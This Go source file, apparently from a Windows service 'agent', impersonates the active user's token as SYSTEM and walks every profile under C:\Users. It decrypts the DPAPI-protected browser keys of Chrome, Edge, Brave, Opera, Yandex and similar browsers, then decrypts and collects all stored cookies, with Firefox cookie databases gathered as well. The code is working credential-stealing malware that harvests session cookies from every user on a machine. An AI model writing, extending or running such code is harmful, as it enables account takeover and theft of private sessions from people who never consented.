//go:build windows

// language: Go, file: agent/internal/cookie/scan_windows.go
// Descoberta e decifra no Windows. A chave AES-256 do Chromium fica no
// Local State protegida por DPAPI; cada cookie é "v10" + nonce(12) +
// ciphertext + tag(16) em AES-256-GCM. Chrome antigo (<80) usava CBC.
package cookie

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"os"
	"path/filepath"
	"runtime"
	"sort"
	"strings"
	"unsafe"

	"golang.org/x/sys/windows"
)

var procImpersonateLoggedOnUser = windows.NewLazySystemDLL("advapi32.dll").NewProc("ImpersonateLoggedOnUser")

// impersonateActiveUser assume o token do usuário do console. O serviço roda
// como SYSTEM; a chave DPAPI do Chrome é por usuário, então só decifra dentro
// do contexto de quem abriu a sessão. Devolve uma função para reverter.
func impersonateActiveUser() (func(), bool) {
	sid := windows.WTSGetActiveConsoleSessionId()
	if sid == 0xFFFFFFFF {
		return nil, false
	}
	var tok windows.Token
	if err := windows.WTSQueryUserToken(sid, &tok); err != nil {
		return nil, false
	}
	defer tok.Close()
	r, _, _ := procImpersonateLoggedOnUser.Call(uintptr(tok))
	if r == 0 {
		return nil, false
	}
	return func() { _ = windows.RevertToSelf() }, true
}

type chromiumApp struct {
	name string
	rel  string // relativo a AppData\Local (ou AppData\Roaming)
	base string // "local" | "roaming"
}

var chromiumApps = []chromiumApp{
	{"Chrome", `Google\Chrome\User Data`, "local"},
	{"Edge", `Microsoft\Edge\User Data`, "local"},
	{"Brave", `BraveSoftware\Brave-Browser\User Data`, "local"},
	{"Chromium", `Chromium\User Data`, "local"},
	{"Vivaldi", `Vivaldi\User Data`, "local"},
	{"Yandex", `Yandex\YandexBrowser\User Data`, "local"},
	{"Opera", `Opera Software\Opera Stable`, "roaming"},
	{"Opera GX", `Opera Software\Opera GX Stable`, "roaming"},
}

func homes() []string {
	var out []string
	seen := map[string]bool{}
	add := func(p string) {
		if p == "" || seen[strings.ToLower(p)] || !dirExists(p) {
			return
		}
		seen[strings.ToLower(p)] = true
		out = append(out, p)
	}
	if h, err := os.UserHomeDir(); err == nil {
		add(h)
	}
	if entries, err := os.ReadDir(`C:\Users`); err == nil {
		for _, e := range entries {
			if e.IsDir() {
				add(filepath.Join(`C:\Users`, e.Name()))
			}
		}
	}
	sort.Strings(out)
	return out
}

type windowsDecryptor struct {
	key []byte
	err error
}

func newWindowsDecryptor(root string) *windowsDecryptor {
	d := &windowsDecryptor{}
	raw, err := os.ReadFile(filepath.Join(root, "Local State"))
	if err != nil {
		d.err = err
		return d
	}
	var st struct {
		OSCrypt struct {
			EncryptedKey string `json:"encrypted_key"`
		} `json:"os_crypt"`
	}
	if err := json.Unmarshal(raw, &st); err != nil || st.OSCrypt.EncryptedKey == "" {
		d.err = errNoKey
		return d
	}
	blob, err := base64.StdEncoding.DecodeString(st.OSCrypt.EncryptedKey)
	if err != nil {
		d.err = err
		return d
	}
	blob = bytes.TrimPrefix(blob, []byte("DPAPI"))
	key, err := dpapiDecrypt(blob)
	if err != nil {
		d.err = err
		return d
	}
	if len(key) != 32 {
		d.err = errNoKey
		return d
	}
	d.key = key
	return d
}

func dpapiDecrypt(data []byte) ([]byte, error) {
	var in, out windows.DataBlob
	in.Size = uint32(len(data))
	if len(data) > 0 {
		in.Data = &data[0]
	}
	if err := windows.CryptUnprotectData(&in, nil, nil, 0, nil, 0, &out); err != nil {
		return nil, err
	}
	defer windows.LocalFree(windows.Handle(unsafe.Pointer(out.Data)))
	if out.Data == nil || out.Size == 0 {
		return nil, errNoKey
	}
	return unsafe.Slice(out.Data, out.Size), nil
}

func (d *windowsDecryptor) decrypt(blob []byte) (string, error) {
	if d.err != nil || len(d.key) == 0 {
		return "", errNoKey
	}
	switch {
	case hasPrefix(blob, "v20"):
		return "", errAppBound
	case hasPrefix(blob, "v10"), hasPrefix(blob, "v11"):
		body := blob[3:]
		if len(body) >= 12+16 {
			nonce := body[:12]
			ct := body[12 : len(body)-16]
			tag := body[len(body)-16:]
			if pt, err := aesGCMDecrypt(d.key, nonce, ct, tag); err == nil {
				return string(pt), nil
			}
		}
		// Chrome < 80: AES-256-CBC com IV de espaços.
		if pt, err := aesCBCDecrypt(d.key, body, spacesIV); err == nil {
			return string(pt), nil
		}
		return "", errNoKey
	default:
		return string(blob), nil
	}
}

func scan(stop <-chan struct{}, logf func(string, string, ...any), emit func(Cookie)) (int, int, int, error) {
	logf = safeLogf(logf)
	// DPAPI é por usuário: prende a goroutine ao thread e assume o token do
	// console enquanto lê o Local State.
	runtime.LockOSThread()
	defer runtime.UnlockOSThread()
	if revert, ok := impersonateActiveUser(); ok {
		defer revert()
		logf("info", "contexto do usuário do console assumido para o DPAPI")
	}
	hs := homes()
	if len(hs) == 0 {
		return 0, 0, 0, errNoHome
	}
	logf("info", "perfis de usuário: %s", strings.Join(hs, ", "))

	seen := seenSet{}
	profiles, files, total := 0, 0, 0

	for _, h := range hs {
		if stopped(stop) {
			return profiles, files, total, nil
		}
		local := filepath.Join(h, `AppData\Local`)
		roaming := filepath.Join(h, `AppData\Roaming`)

		for _, app := range chromiumApps {
			base := local
			if app.base == "roaming" {
				base = roaming
			}
			root := filepath.Join(base, app.rel)
			if !dirExists(root) {
				continue
			}
			dec := newWindowsDecryptor(root)
			if dec.err != nil {
				logf("aviso", "%s: chave DPAPI indisponível (%v)", app.name, dec.err)
			}
			for _, prof := range chromiumProfiles(root) {
				if stopped(stop) {
					return profiles, files, total, nil
				}
				for _, db := range chromiumCookieFiles(prof) {
					if !seen.first(db) {
						continue
					}
					files++
					n, err := readChrome(db, app.name, profileName(prof), dec.decrypt, emit, logf)
					if err != nil {
						logf("aviso", "%s/%s: %v", app.name, profileName(prof), err)
						continue
					}
					if n > 0 {
						profiles++
						total += n
						logf("ok", "%s/%s: %d cookies", app.name, profileName(prof), n)
					}
				}
			}
		}

		fx := filepath.Join(h, `AppData\Roaming\Mozilla\Firefox\Profiles`)
		matches, _ := filepath.Glob(filepath.Join(fx, "*", "cookies.sqlite"))
		for _, db := range matches {
			if !statFile(db) || !seen.first(db) {
				continue
			}
			files++
			prof := profileName(filepath.Dir(db))
			n, err := readFirefox(db, "Firefox", prof, emit)
			if err != nil {
				logf("aviso", "Firefox/%s: %v", prof, err)
				continue
			}
			if n > 0 {
				profiles++
				total += n
				logf("ok", "Firefox/%s: %d cookies", prof, n)
			}
		}
	}
	return profiles, files, total, nil
}
